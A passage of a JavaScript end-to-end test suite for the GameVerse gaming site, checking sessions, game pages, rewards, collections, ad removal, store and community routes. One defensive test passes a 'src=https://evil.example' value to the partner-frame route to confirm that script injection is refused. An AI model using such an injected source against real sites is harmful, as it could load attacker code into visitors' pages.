  const s1j = await s1.json();
  ok('sessions list flags exactly one current', s1.status === 200 && Array.isArray(s1j.sessions) && s1j.sessions.length >= 1 && s1j.sessions.filter((x) => x.current).length === 1);
  const ro = await fetch(BASE + '/api/sessions/revoke-others', { method: 'POST', headers: { Cookie: COOKIE } });
  const s2 = await (await fetch(BASE + '/api/sessions', { headers: { Cookie: COOKIE } })).json();
  ok('revoke-others keeps only current device', ro.status === 200 && s2.sessions.length === 1 && s2.sessions[0].current === true && (await get('/api/profile')).status === 200);
  ok('profile shows sessions panel', (await get('/profile')).text.includes('data-testid="sessions-panel"'));
}
if (SESS_COOKIE) {
  const sl = await (await fetch(BASE + '/api/sessions', { headers: { Cookie: SESS_COOKIE } })).json();
  const mine = (sl.sessions || []).find((x) => x.current);
  const rv = await fetch(BASE + '/api/sessions/revoke', { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: SESS_COOKIE }, body: JSON.stringify({ id: mine?.id }) });
  const after = await fetch(BASE + '/api/profile', { headers: { Cookie: SESS_COOKIE } });
  ok('revoking my current session kills the cookie', !!mine && rv.status === 200 && after.status === 401 || after.status === 200 && JSON.parse(await after.clone().text())?.user === null);
}


/* ---------- R110: new originals orbit-catch + brick-storm ---------- */
for (const [slug, title] of [['orbit-catch', 'Orbit Catch'], ['brick-storm', 'Brick Storm']]) {
  const gp = await get(`/games/${slug}`);
  ok(`new original ${slug} page live`, gp.status === 200 && gp.text.includes(title));
}
ok('new originals localized (es)', (await get('/games/orbit-catch?lang=es')).text.includes('Defiende la estación'));
ok('originals library keeps older originals', (await get('/original-games')).text.includes('Orbit Catch') && (await get('/original-games')).text.includes('Brick Storm'));

if (AUTHED) {
  for (const slug of ['orbit-catch', 'brick-storm']) {
    const pp = await get(`/play/${slug}`);
    ok(`new original ${slug} play page live`, pp.status === 200 && pp.text.includes(slug));
  }
  {
    const fs = await import('node:fs');
    const gc = fs.readFileSync('src/components/games/GameCanvas.tsx', 'utf8');
    const engines = ['memory-grid', 'numfuse', 'pixel-trail', 'neon-lane', 'shadow-dash', 'jewel-quest', 'nitro-street', 'orbit-catch', 'brick-storm'];
    for (const k of engines) {
      ok(`engine ${k} registered in MODULES`, gc.includes(`import('@/games/engines/${k}')`) && fs.existsSync(`src/games/engines/${k}.ts`));
    }
  }
  const ps = await post('/api/play-sessions', { slug: 'orbit-catch', score: 120, durationSec: 8 });
  const meN = JSON.parse((await get('/api/profile')).text);
  const lbN = await get('/api/leaderboard?slug=orbit-catch');
  ok('new original records real sessions + leaderboard', ps.status === 200 && lbN.text.includes(meN.user.username));
}


/* ---------- R111: PWA manifest + app identity assets ---------- */
{
  const mf = await get('/manifest.webmanifest');
  ok('web manifest served', mf.status === 200 && mf.text.includes('GameVerse') && mf.text.includes('maskable'));
  const ic = await get('/icons/icon-192.png');
  ok('PWA icon served', ic.status === 200);
}


/* ---------- R111b: direct APK download link ---------- */
{
  const ap = await get('/dl/gameverse-2.7.0.apk');
  ok('direct APK download served', ap.status === 200);
}


/* ---------- R113: achievements catalog, progress & unlock toast payload ---------- */
{
  const ap = await get('/achievements');
  ok('achievements catalog live', ap.status === 200 && ap.text.includes('Welcome') && ap.text.includes('holders'));
  ok('achievements localized (ar)', (await get('/achievements?lang=ar')).text.includes('الإنجازات'));
  ok('new badges in catalog', ap.text.includes('ach-card-original-fan') && ap.text.includes('ach-card-marathoner'));
}

if (AUTHED) {
  const pr = await post('/api/play-sessions', { slug: 'numfuse', score: 5, durationSec: 3 });
  const pj = JSON.parse(pr.text);
  ok('play-sessions returns awarded array', pr.status === 200 && Array.isArray(pj.awarded));
  const ap2 = await get('/achievements');
  ok('earned badge marked on catalog', ap2.text.includes('ach-earned-first-play'));
}


/* ---------- R114: daily rewards, streaks & global edge ---------- */
{
  const ping = await get('/api/edge/ping');
  ok('edge ping reports region', ping.status === 200 && JSON.parse(ping.text).region !== undefined);
  const cov = await get('/covers/orbit-catch.jpg');
  ok('covers immutable-cached at CDN', cov.status === 200 && String(cov.headers.get('cache-control')).includes('immutable'));
  const rwAnon = await fetch(BASE + '/api/rewards');
  ok('rewards status requires auth', rwAnon.status === 401);
}

if (AUTHED) {
  const st1 = await get('/api/rewards');
  ok('rewards status shape', st1.status === 200 && JSON.parse(st1.text).canClaim !== undefined);
  const pre = JSON.parse(st1.text);
  const c1 = await post('/api/rewards/claim', {});
  const c2 = await post('/api/rewards/claim', {});
  ok('daily claim once then 409', pre.canClaim ? (c1.status === 200 && c2.status === 409) : (c1.status === 409 && c2.status === 409));
  const st2 = JSON.parse((await get('/api/rewards')).text);
  ok('streak/points recorded', st2.points > 0 && st2.current >= 1 && st2.canClaim === false);
  const pf = await get('/profile');
  ok('profile shows rewards panel', pf.text.includes('rewards-panel'));
}

/* ---------- R115: real-games trio (platformer + shooter originals, SuperTux) ---------- */
for (const [slug, title] of [['pixel-peaks', 'Pixel Peaks'], ['star-siege', 'Star Siege'], ['supertux', 'SuperTux']]) {
  const gp = await get(`/games/${slug}`);
  ok(`trio page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  const st = await get('/games/supertux');
  ok('supertux is honest GPL download with official binaries', st.text.includes('GPL-3.0')
    && st.text.includes('github.com/SuperTux/supertux/releases/download/v0.7.0/SuperTux-v0.7.0-win64.msi')
    && st.text.includes('SuperTux-v0.7.0-arm64-v8a.apk'));
  ok('trio localized (es)', (await get('/games/pixel-peaks?lang=es')).text.includes('Plataformas lateral real'));
  ok('trio localized (ar)', (await get('/games/supertux?lang=ar')).text.includes('توكس'));
  const homeT = (await get('/')).text;
  ok('home surfaces the trio', homeT.includes('Pixel Peaks') && homeT.includes('Star Siege') && homeT.includes('SuperTux'));
  const og = (await get('/original-games')).text;
  ok('originals library lists new duo', og.includes('Pixel Peaks') && og.includes('Star Siege'));
  for (const c of ['/covers/pixel-peaks.jpg', '/covers/star-siege.jpg', '/covers/supertux.png']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

if (AUTHED) {
  for (const slug of ['pixel-peaks', 'star-siege']) {
    const pp = await get(`/play/${slug}`);
    ok(`${slug} play serves engine`, pp.status === 200 && pp.text.includes(`data-engine="${slug}"`));
  }
  {
    const fs = await import('node:fs');
    const gc = fs.readFileSync('src/components/games/GameCanvas.tsx', 'utf8');
    for (const k of ['pixel-peaks', 'star-siege']) {
      ok(`engine ${k} registered in MODULES`, gc.includes(`import('@/games/engines/${k}')`) && fs.existsSync(`src/games/engines/${k}.ts`));
    }
    const playPage = fs.readFileSync('src/app/play/[slug]/page.tsx', 'utf8');
    ok('new engines get touch controls', playPage.includes("'pixel-peaks', 'star-siege'"));
  }
  const meT = JSON.parse((await get('/api/profile')).text);
  const ps1 = await post('/api/play-sessions', { slug: 'pixel-peaks', score: 640, durationSec: 40 });
  const lb1 = await get('/api/leaderboard?slug=pixel-peaks');
  ok('pixel-peaks records session + leaderboard', ps1.status === 200 && lb1.text.includes(meT.user.username));
  const ps2 = await post('/api/play-sessions', { slug: 'star-siege', score: 1500, durationSec: 65 });
  const lb2 = await get('/api/leaderboard?slug=star-siege');
  ok('star-siege records session + leaderboard', ps2.status === 200 && lb2.text.includes(meT.user.username));
  const dl = await post('/api/downloads', { slug: 'supertux', assetIndex: 0 });
  const dlJ = JSON.parse(dl.text);
  ok('supertux download log returns official msi url', dl.status === 200 && dlJ.ok === true && String(dlJ.url).includes('SuperTux-v0.7.0-win64.msi'));
}

/* ---------- R116: collections, editor's picks & deterministic game-of-the-day ---------- */
{
  const cp = await get('/collections');
  ok('collections index live', cp.status === 200 && cp.text.includes('data-testid="collections-page"') && cp.text.includes('data-testid="gotd-teaser"'));
  const ec = await get('/collections/editors-picks');
  ok('editors-picks page lists curated items with notes', ec.status === 200 && ec.text.includes('data-testid="collection-items"')
    && ec.text.includes('Mindustry') && ec.text.includes('SuperTux') && ec.text.includes('data-testid="curator-note"'));
  const g1 = await get('/game-of-the-day');
  const g2 = await get('/game-of-the-day');
  const slugOf = (t2) => (t2.match(/data-gotd-slug="([^"]+)"/) || [])[1] ?? '';
  ok('game-of-the-day deterministic per day', g1.status === 200 && slugOf(g1.text) !== '' && slugOf(g1.text) === slugOf(g2.text));
  const a1 = await get('/game-of-the-day?date=2026-10-20');
  const a2 = await get('/game-of-the-day?date=2026-10-21');
  ok('archive dates resolve distinct picks', a1.status === 200 && a2.status === 200 && slugOf(a1.text) !== '' && slugOf(a1.text) !== slugOf(a2.text));
  const bad = await get('/game-of-the-day?date=nope');
  ok('invalid archive date falls back to today', bad.status === 200 && slugOf(bad.text) === slugOf(g1.text));
  ok('past picks table rendered', g1.text.includes('data-testid="gotd-page"') && (g1.text.match(/\/game-of-the-day\?date=/g) || []).length >= 7);
  const hm = (await get('/')).text;
  ok('home shows gotd banner + editors picks', hm.includes('data-testid="gotd-banner"') && hm.includes('data-testid="editors-picks"') && hm.includes('data-testid="pick-note"'));
  ok('collections localized (ar)', (await get('/collections?lang=ar')).text.includes('مختارات المحرر') && (await get('/game-of-the-day?lang=ar')).text.includes('لعبة اليوم'));
  const sm = await get('/sitemap.xml');
  ok('sitemap lists collections + gotd', sm.text.includes('/collections') && sm.text.includes('/game-of-the-day'));
  const anonAdm = await fetch(BASE + '/api/admin/collections', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ action: 'toggle', collectionSlug: 'editors-picks' }) });
  ok('collections api rejects anon', [401, 403].includes(anonAdm.status));
}

if (AUTHED) {
  const nonAdm = await fetch(BASE + '/api/admin/collections', { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: COOKIE }, body: JSON.stringify({ action: 'toggle', collectionSlug: 'editors-picks' }) });
  ok('collections api rejects non-admin players', nonAdm.status === 403);
}
if (ADMIN_COOKIE) {
  const admPost = (body) => fetch(BASE + '/api/admin/collections', { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: ADMIN_COOKIE }, body: JSON.stringify(body) });
  const addR = await admPost({ action: 'add', collectionSlug: 'editors-picks', gameSlug: 'numfuse', note: 'qa temp pick' });
  const withNum = await get('/collections/editors-picks');
  ok('admin can add curated item', addR.status === 200 && withNum.text.includes('NumFuse') && withNum.text.includes('qa temp pick'));
  const rmR = await admPost({ action: 'remove', collectionSlug: 'editors-picks', gameSlug: 'numfuse' });
  const withoutNum = await get('/collections/editors-picks');
  ok('admin can remove curated item', rmR.status === 200 && !withoutNum.text.includes('qa temp pick'));
  const t1 = await admPost({ action: 'toggle', collectionSlug: 'editors-picks' });
  const hiddenIdx = await get('/collections');
  const hiddenPage = await get('/collections/editors-picks');
  ok('toggling hides collection from visitors', t1.status === 200 && !hiddenIdx.text.includes('/collections/editors-picks') && hiddenPage.status === 404);
  const t2 = await admPost({ action: 'toggle', collectionSlug: 'editors-picks' });
  const backIdx = await get('/collections');
  ok('toggling back restores collection', t2.status === 200 && backIdx.text.includes('/collections/editors-picks') && (await get('/collections/editors-picks')).status === 200);
  const admPage = await fetch(BASE + '/admin/collections', { headers: { Cookie: ADMIN_COOKIE } });
  ok('admin collections console renders', admPage.status === 200 && (await admPage.text()).includes('data-testid="admin-collections"'));
}

/* ---------- R117: strategy duo (tower defense + mini golf) ---------- */
for (const [slug, title] of [['rune-bastion', 'Rune Bastion'], ['pocket-putt', 'Pocket Putt']]) {
  const gp = await get(`/games/${slug}`);
  ok(`duo page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  ok('duo localized (es)', (await get('/games/rune-bastion?lang=es')).text.includes('Defensa de torres real'));
  ok('duo localized (ar)', (await get('/games/pocket-putt?lang=ar')).text.includes('غولف مصغّر'));
  const homeD = (await get('/')).text;
  ok('home surfaces the duo', homeD.includes('Rune Bastion') && homeD.includes('Pocket Putt'));
  const ogD = (await get('/original-games')).text;
  ok('originals library lists the duo', ogD.includes('Rune Bastion') && ogD.includes('Pocket Putt'));
  for (const c of ['/covers/rune-bastion.jpg', '/covers/pocket-putt.jpg']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

/* ---------- R118: PWA offline layer (service worker + fallback page) ---------- */
{
  const sw = await get('/sw.js');
  ok('service worker served', sw.status === 200 && String(sw.headers.get('content-type')).includes('javascript'));
  ok('sw precaches shell + offline fallback', sw.text.includes('gv-v3.8.0') && sw.text.includes("'/offline'") && sw.text.includes('/manifest.webmanifest'));
  ok('sw never caches /api/', sw.text.includes("startsWith('/api/')"));
  const off = await get('/offline');
  ok('offline page live + noindex', off.status === 200 && off.text.includes('You are offline') && off.text.includes('noindex'));
  ok('offline page localized (ar)', (await get('/offline?lang=ar')).text.includes('أنت غير متصل'));
}

/* ---------- R122: Adsterra fully removed (owner decision) — prove absence ---------- */
{
  ok('no adsterra on home', !(await get('/')).text.includes('abscloud.org'));
  ok('no adsterra on public game page', !(await get('/games/pocket-putt')).text.includes('abscloud.org'));
  ok('no adsterra on live play gate', !(await get('/play/pocket-putt')).text.includes('abscloud.org'));
}

/* ---------- R134: ads overhaul (2026-10-29) — opt-in, minimal, policy-safe ---------- */
{
  const granted = { Cookie: 'gv_consent=granted' };
  const homeA = (await get('/', granted)).text;
  /* The untrusted networks and hardcoded smart links removed in R134 must never
     come back in server HTML, whatever the consent state. */
  for (const dead of ['data527.click', 'asiafilm.org', 'uplcm.com', 'adsterra', 'abscloud.org', 'js/responsive.js']) {
    ok(`removed ad host absent from home: ${dead}`, !homeA.includes(dead));
    ok(`removed ad host absent from game page: ${dead}`, !(await get('/games/pocket-putt', granted)).text.includes(dead));
  }
  /* Third-party tags only ever appear when the owner whitelists them by env. */
  const networksOn = (process.env.GV_AD_NETWORKS ?? '').trim() !== '';
  ok('no axiom loader unless GV_AD_NETWORKS enables it', networksOn || !homeA.includes('cdn.axiomads.io'));
  ok('no perch space unless GV_AD_NETWORKS enables it', networksOn || !homeA.includes('data-perch-space'));
  ok('no apitiny loader unless GV_AD_NETWORKS enables it', networksOn || !homeA.includes('cdn.apitiny.net'));
  /* The former full-page sponsored showcase and sandboxed banner route are gone. */
  ok('full-page sponsored showcase removed', !homeA.includes('data-testid="sponsored-showcase"') && !homeA.includes('Large sponsored page'));
  ok('legacy sponsored banner route removed', (await get('/sponsored-banner', granted)).status === 404);
  ok('ad never covers or gates the page content', !homeA.includes('min-h-[92svh]'));
  /* Partner cards are pure anchors, click-only, and env-driven. */
  const linksOn = (process.env.NEXT_PUBLIC_GV_SPONSORED_LINKS ?? '').trim() !== '';
  ok('sponsored card only when NEXT_PUBLIC_GV_SPONSORED_LINKS is set', linksOn || !homeA.includes('data-testid="sponsored-card"'));
  ok('sponsored card never injects a script or iframe', !/<(script|iframe)[^>]+sponsored/.test(homeA));
  /* Ad-free surfaces stay ad-free. */
  for (const path of ['/play/pocket-putt', '/login', '/profile', '/admin']) {
    const body = (await get(path, granted)).text;
    ok(`ad-free route has no ad markup: ${path}`, !body.includes('adsbygoogle') && !body.includes('cdn.axiomads.io') && !body.includes('data-perch-space'));
  }
  /* Policy & consent. */
  const privacyBody = (await get('/privacy')).text;
  ok('privacy explains opt-in ads and ad-free surfaces', privacyBody.includes('Advertising is optional and off unless the site owner turns it on') && privacyBody.includes('No ad script or ad frame ever loads'));
  ok('privacy mentions sponsored partner card labelling', privacyBody.includes('Sponsored') && privacyBody.includes('rel=sponsored'));
  /* ads.txt is honest: publisher lines when configured, 404 otherwise. */
  const adsTxt = await get('/ads.txt');
  const configured = (process.env.ADS_ENABLED === '1') && Boolean((process.env.ADS_TXT ?? process.env.ADSENSE_ADS_TXT ?? '').trim());
  ok('ads.txt matches configuration (200 with lines or 404)', configured ? (adsTxt.status === 200 && adsTxt.text.includes('pub-')) : adsTxt.status === 404);
}


/* ---------- R135: third-party partner tags — isolated frame, split from AdSense ---------- */
{
  const granted = { Cookie: 'gv_consent=granted' };
  const partners = (process.env.GV_AD_PARTNERS ?? '').trim();
  const mode = (process.env.GV_AD_MODE ?? 'split').trim();
  const home = (await get('/', granted)).text;
  /* The network script must never sit in a GameVerse document. */
  ok('partner tag script never inline on home', !home.includes('bauval.org') && !/id="container-[a-f0-9]{16,}"/.test(home));
  ok('partner zone only inside an iframe when configured', partners === '' || home.includes('/partner-frame?p=') || !home.includes('data-testid="partner-zone"'));
  /* Frame route: allow-listed partners only, blank otherwise. */
  const unknown = await get('/partner-frame?p=does-not-exist', granted);
  ok('partner frame blank for unknown partner', unknown.status === 200 && !unknown.text.includes('bauval.org'));
  const denied = await get('/partner-frame?p=bauval&path=/games', { Cookie: 'gv_consent=denied' });
  ok('partner frame blank without consent', denied.status === 200 && !denied.text.includes('bauval.org'));
  const adFree = await get('/partner-frame?p=bauval&path=/play/dune-duel', granted);
  ok('partner frame blank on ad-free route', adFree.status === 200 && !adFree.text.includes('bauval.org'));
  if (partners !== '') {
    ok('partner frame serves tag for allow-listed partner on eligible route', (await get('/partner-frame?p=bauval&path=/games', granted)).text.includes('bauval.org'));
    ok('partner frame refuses arbitrary src injection', !(await get('/partner-frame?p=bauval&path=/games&src=https://evil.example', granted)).text.includes('evil.example'));
    ok('partner iframe is sandboxed without same-origin or top navigation', home.includes('allow-scripts allow-popups') && !home.includes('allow-same-origin') || !home.includes('data-testid="partner-zone"'));
    /* split mode: a page with the partner tag must not ship an AdSense unit */
    if (mode === 'split' && home.includes('data-testid="partner-zone"')) {
      ok('split mode keeps AdSense off partner pages', !home.includes('class="adsbygoogle"'));
    }
  }
  ok('privacy discloses the isolated third-party frame', (await get('/privacy')).text.includes('dedicated same-origin frame'));
}

/* ---------- R120: survivor + sokoban originals ---------- */
for (const [slug, title] of [['nova-horde', 'Nova Horde'], ['crate-courier', 'Crate Courier']]) {
  const gp = await get(`/games/${slug}`);
  ok(`duo page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  ok('duo localized (es)', (await get('/games/nova-horde?lang=es')).text.includes('Supervivencia bullet-heaven'));
  ok('duo localized (ar)', (await get('/games/crate-courier?lang=ar')).text.includes('سوكوبان'));
  const homeD = (await get('/')).text;
  ok('home surfaces the duo', homeD.includes('Nova Horde') && homeD.includes('Crate Courier'));
  const ogD = (await get('/original-games')).text;
  ok('originals library lists the duo', ogD.includes('Nova Horde') && ogD.includes('Crate Courier'));
  for (const c of ['/covers/nova-horde.jpg', '/covers/crate-courier.jpg']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

/* ---------- R121: pinball + artillery originals ---------- */
for (const [slug, title] of [['silver-tilt', 'Silver Tilt'], ['dune-duel', 'Dune Duel']]) {
  const gp = await get(`/games/${slug}`);
  ok(`duo page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  ok('duo localized (es)', (await get('/games/silver-tilt?lang=es')).text.includes('Pinball real'));
  ok('duo localized (ar)', (await get('/games/dune-duel?lang=ar')).text.includes('فوهة دائمة'));
  const homeD = (await get('/')).text;
  ok('home surfaces the duo', homeD.includes('Silver Tilt') && homeD.includes('Dune Duel'));
  const ogD = (await get('/original-games')).text;
  ok('originals library lists the duo', ogD.includes('Silver Tilt') && ogD.includes('Dune Duel'));
  for (const c of ['/covers/silver-tilt.jpg', '/covers/dune-duel.jpg']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

if (AUTHED) {
  for (const slug of ['rune-bastion', 'pocket-putt']) {
    const pp = await get(`/play/${slug}`);
    ok(`${slug} play serves engine`, pp.status === 200 && pp.text.includes(`data-engine="${slug}"`));
  }
  {
    const fs2 = await import('node:fs');
    ok('SwRegister mounted in root layout', fs2.readFileSync('src/app/layout.tsx', 'utf8').includes('<SwRegister />'));
    ok('offline fallback component wired', fs2.existsSync('src/app/offline/page.tsx') && fs2.existsSync('src/components/layout/OfflineRetry.tsx') && fs2.existsSync('public/sw.js'));
  }
  for (const slug of ['nova-horde', 'crate-courier', 'silver-tilt', 'dune-duel']) {
    const pp = await get(`/play/${slug}`);
    ok(`${slug} play serves engine`, pp.status === 200 && pp.text.includes(`data-engine="${slug}"`));
  }
  {
    const fs3 = await import('node:fs');
    for (const k of ['nova-horde', 'crate-courier', 'silver-tilt', 'dune-duel']) {
      ok(`engine ${k} registered in MODULES`, fs3.readFileSync('src/components/games/GameCanvas.tsx', 'utf8').includes(`import('@/games/engines/${k}')`) && fs3.existsSync(`src/games/engines/${k}.ts`));
    }
  }
  {
    const meD = JSON.parse((await get('/api/profile')).text);
    const ps1 = await post('/api/play-sessions', { slug: 'nova-horde', score: 2600, durationSec: 300 });
    const lb1 = await get('/api/leaderboard?slug=nova-horde');
    ok('nova-horde records session + leaderboard', ps1.status === 200 && lb1.text.includes(meD.user.username));
    const ps2 = await post('/api/play-sessions', { slug: 'crate-courier', score: 4200, durationSec: 420 });
    const lb2 = await get('/api/leaderboard?slug=crate-courier');
    ok('crate-courier records session + leaderboard', ps2.status === 200 && lb2.text.includes(meD.user.username));
    const ps3 = await post('/api/play-sessions', { slug: 'silver-tilt', score: 18750, durationSec: 210 });
    const lb3 = await get('/api/leaderboard?slug=silver-tilt');
    ok('silver-tilt records session + leaderboard', ps3.status === 200 && lb3.text.includes(meD.user.username));
    const ps4 = await post('/api/play-sessions', { slug: 'dune-duel', score: 1240, durationSec: 300 });
    const lb4 = await get('/api/leaderboard?slug=dune-duel');
    ok('dune-duel records session + leaderboard', ps4.status === 200 && lb4.text.includes(meD.user.username));
  }
  {
    const pp = await get('/play/pocket-putt');
    ok('no adsterra on live play screen (authed)', pp.status === 200 && !pp.text.includes('abscloud.org'));
    ok('no axiom on live play screen (authed)', !pp.text.includes('axiom-ad-'));
    ok('no perch on live play screen (authed)', !pp.text.includes('data-perch-space'));
    ok('no tinyadz on live play screen (authed)', !pp.text.includes('apitiny'));
    if (ADMIN_COOKIE) {
      const admRes = await fetch(BASE + '/admin', { redirect: 'manual', headers: { Cookie: ADMIN_COOKIE } });
      const admText = await admRes.text();
      ok('no adsterra on admin surface', admRes.status === 200 && !admText.includes('abscloud.org'));
      ok('no axiom on admin surface', !admText.includes('axiom-ad-'));
      ok('no perch on admin surface', !admText.includes('data-perch-space'));
      ok('no tinyadz on admin surface', !admText.includes('apitiny'));
    }
  }
  {
    const fs = await import('node:fs');
    const gc = fs.readFileSync('src/components/games/GameCanvas.tsx', 'utf8');
    for (const k of ['rune-bastion', 'pocket-putt']) {
      ok(`engine ${k} registered in MODULES`, gc.includes(`import('@/games/engines/${k}')`) && fs.existsSync(`src/games/engines/${k}.ts`));
    }
  }
  const meD = JSON.parse((await get('/api/profile')).text);
  const ps1 = await post('/api/play-sessions', { slug: 'rune-bastion', score: 1450, durationSec: 240 });
  const lb1 = await get('/api/leaderboard?slug=rune-bastion');
  ok('rune-bastion records session + leaderboard', ps1.status === 200 && lb1.text.includes(meD.user.username));
  const ps2 = await post('/api/play-sessions', { slug: 'pocket-putt', score: 1600, durationSec: 180 });
  const lb2 = await get('/api/leaderboard?slug=pocket-putt');
  ok('pocket-putt records session + leaderboard', ps2.status === 200 && lb2.text.includes(meD.user.username));
}

/* ---------- v3.12: personal For You discovery hub ---------- */
{
  const fy = await get('/for-you');
  if (!AUTHED) {
    ok('for-you requires sign-in', [302, 307].includes(fy.status) && String(fy.headers.get('location')).includes('/login'));
    ok('anon home has no personal shelf', !(await get('/')).text.includes('data-testid="for-you-home"'));
  } else {
    ok('for-you hub live for player', fy.status === 200 && fy.text.includes('data-testid="for-you-page"') && fy.text.includes('data-testid="for-you-dashboard"'));
    ok('for-you shows real activity stats', fy.text.includes('data-testid="for-you-stats"') && fy.text.includes('Continue playing') && fy.text.includes('Recommended next'));
    ok('for-you exposes backlog shelf', fy.text.includes('data-testid="for-you-backlog"') && fy.text.includes('Favorites waiting for a first run'));
    const fyHome = await get('/');
    ok('signed-in home has personal shelf', fyHome.text.includes('data-testid="for-you-home"') && fyHome.text.includes('/for-you'));
    const fyAr = await get('/for-you', { Cookie: 'gv_lang=ar' });
    ok('for-you localized (ar)', fyAr.text.includes('لك خصيصاً') && fyAr.text.includes('تابع اللعب'));
  }
}

/* ---------- Game Store: real games, live + downloads, glowing shelf ---------- */
{
  const shelf = await get('/game-store');
  ok('game store 200 with real shelf', shelf.status === 200 && shelf.text.includes('data-testid="game-store-grid"') && shelf.text.includes('data-testid="game-store-featured"'));
  ok('game store has playable + download real games', shelf.text.includes('/play/') && shelf.text.includes('/games/mindustry'));
  ok('game store hero art served', ((await get('/marketing/game-store-hero.png')).headers.get('content-type') ?? '').includes('image/'));
  ok('optimized animated backdrop assets served', ((await get('/marketing/game-store-hero-800.webp')).headers.get('content-type') ?? '').includes('image/') && ((await get('/marketing/game-store-hero-1400.webp')).headers.get('content-type') ?? '').includes('image/'));
ok('game store uses original cover images', shelf.text.includes('/covers/shadow-dash.jpg?v=gv3') && !shelf.text.includes('data:image/svg+xml;charset=utf-8'));
  ok('game store tabs include android and pc', shelf.text.includes('data-testid="game-store-tabs"') && shelf.text.includes('Android') && shelf.text.includes('PC'));
  const android = await get('/game-store?tab=android');
  ok('game store android filter real', android.status === 200 && android.text.includes('Android'));
  const online = await get('/game-store?tab=online');
  ok('game store online filter real', online.status === 200 && online.text.includes('Shadow Dash'));
  ok('game store category filter', (await get('/game-store?category=racing')).text.includes('SuperTuxKart'));
  ok('game store canonical', shelf.text.includes('rel="canonical"'));
}

/* ---------- G1: global platform — premium store, checkout honesty, library ---------- */
{
  const store = await get('/store');
  ok('store page renders', store.status === 200 && (store.text.includes('data-testid="store-grid"') || store.text.includes('data-testid="store-empty"')));
  const storeAr = await get('/store', { Cookie: 'gv_lang=ar' });
  ok('store localized rtl (ar)', storeAr.status === 200 && storeAr.text.includes('dir="rtl"') && storeAr.text.includes('المتجر المميز'));
  const apiProducts = await get('/api/store/products');
  ok('products api serves server prices', apiProducts.status === 200 && JSON.parse(apiProducts.text).products.every((p) => Number.isInteger(p.price_cents)));
  const checkoutAnon = await post('/api/store/checkout', { items: [{ productId: 1, qty: 1 }] });
  if (!AUTHED) ok('checkout requires auth', checkoutAnon.status === 401);
  else ok('checkout authed reaches validation/provider', [200, 409, 503].includes(checkoutAnon.status));
  const webhook = await post('/api/webhooks/paypal', { id: 'x', event_type: 'X' });
  ok('webhook rejects unsigned/unconfigured', webhook.status === 401 || webhook.status === 503);
  for (const p of ['/cart', '/membership', '/library', '/checkout/cancel']) ok(`G1 page ${p}`, (await get(p)).status === 200);
  if (AUTHED) {
    const lib = await get('/api/library');
    ok('library api authed', lib.status === 200 && Array.isArray(JSON.parse(lib.text).items));
    const orders = await get('/api/store/orders');
    ok('orders api authed', orders.status === 200 && Array.isArray(JSON.parse(orders.text).orders));
    const settleBogus = await post('/api/store/settle', { orderId: '00000000-0000-0000-0000-000000000000' });
    ok('settle unknown order 404', settleBogus.status === 404);
    const checkout = await post('/api/store/checkout', { items: [{ productId: 999999, qty: 1 }] });
    ok('checkout unknown product rejected', [409, 503].includes(checkout.status));
  }
}

/* ---------- G2: memberships (PayPal Subscriptions, server-validated) ---------- */
{
  const mem = await get('/membership');
  ok('membership page renders', mem.status === 200 && (mem.text.includes('data-testid="plans-grid"') || mem.text.includes('data-testid="plans-empty"')));
  const plans = await get('/api/membership');
  ok('membership api public plans', plans.status === 200 && Array.isArray(JSON.parse(plans.text).plans));
  ok('membership cron guarded', (await get('/api/cron/memberships')).status === 401);
  if (!AUTHED) {
    ok('subscribe requires auth', (await post('/api/membership/subscribe', { planId: 1 })).status === 401);
    ok('cancel requires auth', (await post('/api/membership/cancel', {})).status === 401);
    const memRet = await get('/membership/return?subscription_id=I-FAKE');
    ok('membership return gated for anon', [302, 307].includes(memRet.status));
    ok('membership api defaults to free tier', JSON.parse(plans.text).membership.tier === 'free');
  } else {
    ok('membership api serves effective tier', ['free', 'plus', 'pro'].includes(JSON.parse(plans.text).membership.tier));
  }
  if (AUTHED) {
    ok('subscribe bad plan rejected', (await post('/api/membership/subscribe', { planId: 999999 })).status === 400);
    const memAr = await get('/membership', { Cookie: 'gv_lang=ar' });
    ok('membership localized (ar)', memAr.status === 200 && memAr.text.includes('العضوية'));
  }
}

/* ---------- G3: community (server-gated posting, reactions, notifications) ---------- */
{
  const com = await get('/community');
  ok('community page renders', com.status === 200 && com.text.includes('data-testid="community-feed"'));
  ok('community feed api public', (await get('/api/community/posts')).status === 200);
  if (!AUTHED) {
    ok('post requires auth', (await post('/api/community/posts', { body: 'x' })).status === 401);
    ok('follow requires auth', (await post('/api/community/follow', { userId: 'x' })).status === 401);
    ok('notifications require auth', (await get('/api/community/notifications')).status === 401);
  }
  if (AUTHED) {
    const created = await post('/api/community/posts', { body: 'G3 suite post — real content ' + Date.now() });
    ok('post create respects benefit gate', [201, 403].includes(created.status));
    if (created.status === 201) {
      const pid = JSON.parse(created.text).post.id;
      const react = await post(`/api/community/posts/${pid}/react`, { kind: 'like' });
      ok('reaction toggles', react.status === 200);
      const comment = await post(`/api/community/posts/${pid}/comments`, { body: 'suite comment' });
      ok('comment created', comment.status === 201);
      const badReact = await post(`/api/community/posts/${pid}/react`, { kind: 'nope' });
      ok('bad reaction kind rejected', badReact.status === 400);
    }
    const selfFollow = await post('/api/community/follow', { userId: '00000000-0000-0000-0000-000000000000' });
    ok('follow unknown user rejected', selfFollow.status === 400);
    ok('notifications list authed', (await get('/api/community/notifications')).status === 200);
    ok('report validates reason', (await post('/api/community/report', { postId: 1, reason: 'x' })).status === 400);
  }
}

/* ---------- G4 (P4): developer assets + studio stats ---------- */
{
